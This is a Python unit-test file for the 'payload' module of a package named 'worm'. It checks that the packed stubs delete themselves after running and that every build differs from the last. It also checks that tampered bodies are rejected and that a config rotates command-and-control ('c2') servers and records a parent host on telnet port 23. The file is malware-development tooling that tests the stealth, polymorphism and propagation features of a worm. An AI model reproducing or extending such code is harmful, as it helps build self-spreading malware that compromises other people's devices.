import os
import subprocess
import sys
import unittest

from worm import payload


class Pack(unittest.TestCase):
    source = b"import sys\nprint('alive', sys.argv[1])\n"

    def setUp(self):
        self.cfg = payload.default_cfg()
        self.artifact = payload.build(self.cfg, source=self.source)

    def run_stub(self, blob):
        path = payload.write(blob)
        proc = subprocess.run([sys.executable, "-B", path, "arg"],
                              capture_output=True, text=True, timeout=20)
        return proc, path

    def test_stub_runs_and_deletes_itself(self):
        proc, path = self.run_stub(self.artifact)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(proc.stdout.strip(), "alive arg")
        self.assertFalse(os.path.exists(path))

    def test_unpack_roundtrip(self):
        cfg, source = payload.unpack(self.artifact)
        self.assertEqual(cfg["id"], self.cfg["id"])
        self.assertEqual(source, self.source)

    def test_every_build_is_different(self):
        other = payload.build(self.cfg, source=self.source)
        self.assertNotEqual(self.artifact, other)
        self.assertEqual(payload.unpack(other)[1], self.source)

    def test_tampered_body_is_rejected(self):
        match = payload.PARTS.search(self.artifact)
        start, end = match.span(3)
        broken = bytearray(self.artifact)
        index = start + (end - start) // 2
        broken[index] = ord("A") if broken[index] != ord("A") else ord("B")
        proc, _ = self.run_stub(bytes(broken))
        self.assertNotEqual(proc.returncode, 0)

    def test_damaged_body_fails_cleanly(self):
        match = payload.PARTS.search(self.artifact)
        start, end = match.span(3)
        broken = self.artifact[:start] + b"!!!" + self.artifact[start + 3:]
        with self.assertRaises(ValueError):
            payload.unpack(broken)

    def test_size_stays_small(self):
        self.assertLess(len(self.artifact), 45000)

    def test_build_cfg_rotates_order_and_sets_parent(self):
        base = {"c2": ["a", "b", "c"], "secret": "aa", "targets": "x", "site": "s"}
        seen = set()
        for _ in range(30):
            built = payload.agent.build_cfg(base, parent="1.2.3.4:23",
                                            secret="bb", ports="23")
            self.assertEqual(built["parent"], "1.2.3.4:23")
            self.assertNotIn("targets", built)
            seen.add(tuple(built["c2"]))
        self.assertGreater(len(seen), 1)


if __name__ == "__main__":
    unittest.main()
